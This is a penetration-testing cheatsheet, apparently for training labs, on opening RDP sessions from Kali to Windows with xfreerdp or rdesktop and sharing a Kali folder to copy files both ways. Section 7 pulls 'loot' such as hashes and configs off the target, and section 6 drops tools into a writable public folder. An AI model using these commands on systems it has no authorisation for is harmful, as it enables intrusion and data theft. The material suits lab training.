# RDP Connection & File Transfer Cheatsheet (Kali to Windows)

When you have valid RDP credentials for a Windows machine, you can open its desktop and mount a Kali folder as a network drive (`\\tsclient\<SHARE_NAME>`). This lets you transfer files both ways without starting an HTTP or SMB server.

## Placeholder Guide

| Placeholder | Meaning | Example |
| :--- | :--- | :--- |
| `<TARGET_IP>` | Target Windows IP address | `10.129.201.55` |
| `<USERNAME>` | Valid Windows username | `Arun` or `htb-student` |
| `<PASSWORD>` | Windows password (keep inside `' '` for symbols like `!` or `@`) | `'Arun@123'` |
| `<SHARE_NAME>` | Name you want to give the shared folder on Windows | `KaliShare` |
| `<LOCAL_PATH>` | Full Kali **folder** path (not a file path) | `/home/kali/Pictures` |
| `<FILE_NAME>` | Name of the file you want to send to Windows | `tool.exe` |
| `<DEST_PATH>` | Destination folder path on Windows | `C:\Users\Public\` |
| `<TARGET_FILE>` | Full path of the Windows file to bring back to Kali | `C:\Users\htb-student\Desktop\loot.txt` |

---

## 1. Basic RDP Connection (`xfreerdp`)

**Run on:** Kali Linux terminal

**Command:**
```bash
xfreerdp /v:<TARGET_IP> /u:<USERNAME> /p:'<PASSWORD>' /cert:ignore -grab-keyboard /dynamic-resolution
```

**Use Case:**
Use this when you only want to access the Windows graphical desktop and do not need to share any folder. It ignores SSL certificate warnings, keeps your Kali keyboard shortcuts working (`-grab-keyboard`), and adjusts the screen size automatically.

**Example:**
```bash
xfreerdp /v:10.129.201.55 /u:Arun /p:'Arun@123' /cert:ignore -grab-keyboard /dynamic-resolution
```

---

## 2. RDP Connection with Shared Kali Folder (`xfreerdp`)

**Run on:** Kali Linux terminal

**Command:**
```bash
xfreerdp /v:<TARGET_IP> /u:<USERNAME> /p:'<PASSWORD>' /drive:<SHARE_NAME>,<LOCAL_PATH> /cert:ignore -grab-keyboard /dynamic-resolution
```

**Use Case:**
Use this when you want to log in to the Windows desktop **and** share a Kali folder inside Windows as `\\tsclient\<SHARE_NAME>`. It is helpful for easy two-way file transfer during labs.
*(Tip: Always pass a dedicated **folder** path, not a single file name or sensitive system folders like `/etc`.)*

**Example:**
```bash
xfreerdp /v:10.129.201.55 /u:Arun /p:'Arun@123' /drive:KaliShare,/home/kali/Pictures /cert:ignore -grab-keyboard /dynamic-resolution
```

---

## 3. RDP Connection with Shared Folder on Newer Kali (`xfreerdp3`)

**Run on:** Kali Linux terminal

**Command:**
```bash
xfreerdp3 /v:<TARGET_IP> /u:<USERNAME> /p:'<PASSWORD>' /drive:<SHARE_NAME>,<LOCAL_PATH> /cert:ignore -grab-keyboard /dynamic-resolution
```

**Use Case:**
Use this on newer Kali Linux versions (such as Kali 2026.2) if `xfreerdp` gives a syntax error. It typically supports the same flags for connecting and sharing a local folder.

**Example:**
```bash
xfreerdp3 /v:10.129.201.55 /u:Arun /p:'Arun@123' /drive:KaliShare,/home/kali/Pictures /cert:ignore -grab-keyboard /dynamic-resolution
```

---

## 4. Alternative RDP Connection with Shared Folder (`rdesktop`)

**Run on:** Kali Linux terminal

**Command:**
```bash
rdesktop -u <USERNAME> -p '<PASSWORD>' -r disk:<SHARE_NAME>=<LOCAL_PATH> <TARGET_IP>
```

**Use Case:**
Use this as a backup tool if `xfreerdp` is not installed or fails to connect. The `-r disk:` flag mounts your Kali folder inside the Windows session.

**Example:**
```bash
rdesktop -u Arun -p 'Arun@123' -r disk:KaliShare=/home/kali/Pictures 10.129.201.55
```

---

## 5. List Files in the Shared Folder (`dir`)

**Run on:** Windows CMD or PowerShell (inside the RDP session)

**Command:**
```cmd
dir \\tsclient\<SHARE_NAME>
```

**Use Case:**
Use this to check whether your Kali shared folder is mounted correctly and to see all files inside it before copying anything.

**Example:**
```cmd
dir \\tsclient\KaliShare
```

---

## 6. Download a File from Kali to Windows (`copy`)

**Run on:** Windows CMD or PowerShell (inside the RDP session)

**Command:**
```cmd
copy \\tsclient\<SHARE_NAME>\<FILE_NAME> <DEST_PATH>
```

**Use Case:**
Use this to copy tools, scripts, or test files from Kali onto the Windows target. `C:\Users\Public\` is commonly used because low-privileged users usually have write access there.

**Example:**
```cmd
copy \\tsclient\KaliShare\tool.exe C:\Users\Public\
```

---

## 7. Upload a File from Windows to Kali (`copy`)

**Run on:** Windows CMD or PowerShell (inside the RDP session)

**Command:**
```cmd
copy <TARGET_FILE> \\tsclient\<SHARE_NAME>\
```

**Use Case:**
Use this to pull files (such as notes, configs, hashes, or loot) from the Windows target back into your shared Kali folder.

**Example:**
```cmd
copy C:\Users\htb-student\Desktop\loot.txt \\tsclient\KaliShare\
```

---

## GUI Alternative (File Explorer)

If you prefer using the mouse instead of commands, open **This PC** inside the Windows RDP session and look under **Redirected drives and folders** for `<SHARE_NAME> on <HOSTNAME>`.
